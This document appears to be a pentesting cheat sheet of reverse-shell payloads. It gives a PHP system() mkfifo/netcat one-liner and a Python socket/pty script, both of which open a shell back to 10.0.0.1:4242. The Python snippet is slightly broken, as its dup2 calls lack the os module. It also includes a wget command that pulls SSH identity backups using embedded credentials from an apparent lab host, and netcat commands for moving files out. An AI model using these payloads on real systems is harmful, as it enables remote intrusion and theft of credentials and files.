### First, check whether or not this target is allowed to connect
```
tcpdump -i tun0 icmp
ip -a link
```

##### PHP
```
<?php system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4242 >/tmp/f');?>
```

##### Python
```
import socket
import pty
s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.0.0.1",4242))
dup2(s.fileno(),0)
dup2(s.fileno(),1)
dup2(s.fileno(),2)
pty.spawn("/bin/bash")
```

##### File transfer and others
* https://linuxize.com/post/netcat-nc-command-with-examples/
* https://nakkaya.com/2009/04/15/using-netcat-for-file-transfers/
###### Bonus: nc file transfer can bypass password credentials
```
wget http://david:Nowonly4me@10.10.10.165/~david/protected-file-area/backup-ssh-identity-files.tgz
nc won't need Nowonly4me
```
```
# On the receiving end running,
nc -l -p 1234 > out.file
# On the sending end running,
nc -w 3 <IP> 1234 < out.file
